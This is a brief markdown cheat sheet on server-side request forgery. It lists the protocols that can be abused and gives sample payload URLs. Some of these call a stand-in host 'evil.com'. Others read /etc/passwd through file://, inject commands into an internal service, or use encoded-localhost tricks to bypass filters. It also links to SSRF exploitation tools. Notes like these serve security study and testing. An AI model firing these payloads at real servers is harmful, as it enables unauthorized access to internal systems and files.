# Server Side Request Forgery

- SSRF
- Where you force a server to perform requests
- Can be used to access internal resources
- Where user input is not properly sanitised 

## Protocols

- Not just HTTP
- SSRF can be used over:
  - SSH
  - POP3
  - IMAP
  - SMTP
  - FTP
  - GOPHER
  - TFTP

## Finding SSRF

- Setup a server that the victim will connect to 
- Force a connection through the app 

```
https://blah.com/url?url=ftp://evil.com:1234
```

- Force a connection to an internal resource

```
https://blah.com/url?url=http://127.0.0.1:8080
```

## Examples

```
/URL?url=sftp://evil.com:1234
/URL?url=dict://evil:1234/
/URL?url=http://evil.com/gopher.php
/URL?url=tftp://evil.com:1234/TESTUDPPACKET
/URL?url=file:///etc/passwd
/URL?url=ldap://localhost:11111/%0astats%0aquit
```

## Bypasses

```
http://[::]:80/
http://0000::1:80/
http://127.127.127.127
http://127.0.1.3
http://127.0.0.0
http://0177.0.0.1
http://2130706433
http://[0:0:0:0:0:ffff:127.0.0.1]
```

## Tools

<https://github.com/swisskyrepo/SSRFmap>

<https://github.com/tarunkant/Gopherus>

### Resources

<http://blog.safebuff.com/2016/07/03/SSRF-Tips/>

<https://www.hackerone.com/blog-How-To-Server-Side-Request-Forgery-SSRF>